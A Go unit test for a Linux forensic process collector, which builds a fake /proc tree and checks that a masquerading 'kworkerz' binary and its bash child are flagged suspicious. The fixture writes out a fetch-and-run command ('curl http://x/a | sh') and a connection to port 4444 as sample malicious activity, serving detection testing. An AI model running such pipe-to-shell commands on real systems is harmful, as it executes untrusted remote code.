//go:build linux

package process

import (
	"context"
	"strings"
	"testing"

	"github.com/maxb1906/scelle/internal/collect"
	"github.com/maxb1906/scelle/internal/collect/collecttest"
	"github.com/maxb1906/scelle/internal/collect/linuxfs"
	"github.com/maxb1906/scelle/internal/timeline"
)

func stat(pid, comm, ppid, start string) string {
	f := make([]string, 50)
	for i := range f {
		f[i] = "0"
	}
	f[0], f[1], f[2], f[3], f[21] = pid, "("+comm+")", "S", ppid, start
	return strings.Join(f, " ")
}

func TestLinuxProcesses(t *testing.T) {
	root := t.TempDir()
	t.Setenv("SCELLE_PROCROOT", root)
	linuxfs.Fixture(root, map[string]string{
		"/proc/stat":   "cpu 1 2 3\nbtime 1764756000\n",
		"/etc/passwd":  "root:x:0:0::/root:/bin/bash\nwww:x:33:33::/var/www:/usr/sbin/nologin\n",
		"/proc/1/stat": stat("1", "systemd", "0", "100"), "/proc/1/comm": "systemd", "/proc/1/cmdline": "/sbin/init\x00splash",
		"/proc/1/status": "Name:\tsystemd\nUid:\t0\t0\t0\t0\n", "/proc/1/exe": "->/lib/systemd/systemd",
		"/proc/77/stat": stat("77", "x (y) z", "1", "500"), "/proc/77/comm": "kworkerz", "/proc/77/cmdline": "/tmp/.x/kworkerz\x00-c",
		"/proc/77/status": "Uid:\t33\t33\t33\t33\n", "/proc/77/exe": "->/tmp/.x/kworkerz (deleted)",
		"/proc/88/stat": stat("88", "bash", "77", "600"), "/proc/88/comm": "bash", "/proc/88/cmdline": "bash\x00-c\x00curl http://x/a | sh",
	})
	s := collecttest.New()
	s.Shared().Put(collect.KeyConnections, map[uint32][]string{88: {"10.0.0.9:4444"}})
	if err := collectProcesses(context.Background(), s); err != nil {
		t.Fatal(err)
	}
	var ps []Proc
	s.JSON("processus/processus.json", &ps)
	if len(ps) != 3 {
		t.Fatalf("%+v", ps)
	}
	by := map[uint32]Proc{}
	for _, p := range ps {
		by[p.PID] = p
	}
	if p := by[1]; p.User != "root" || p.CommandLine != "/sbin/init splash" || p.Created.Unix() != 1764756001 || p.Marking != timeline.Info {
		t.Fatalf("%+v", p)
	}
	if p := by[77]; !p.ImageDeleted || p.Path != "/tmp/.x/kworkerz" || p.User != "www" || p.PPID != 1 || !p.ParentAlive || p.Marking != timeline.Suspicious || len(p.Reasons) != 2 {
		t.Fatalf("%+v", p)
	}
	if p := by[88]; p.Marking != timeline.Suspicious || len(p.Reasons) != 2 || p.ParentName != "kworkerz" {
		t.Fatalf("%+v", p)
	}
	if !strings.Contains(string(s.Files["processus/arbre.txt"]), "SUSPECT") || len(s.Events) != 3 {
		t.Fatal("arbre ou timeline")
	}
}
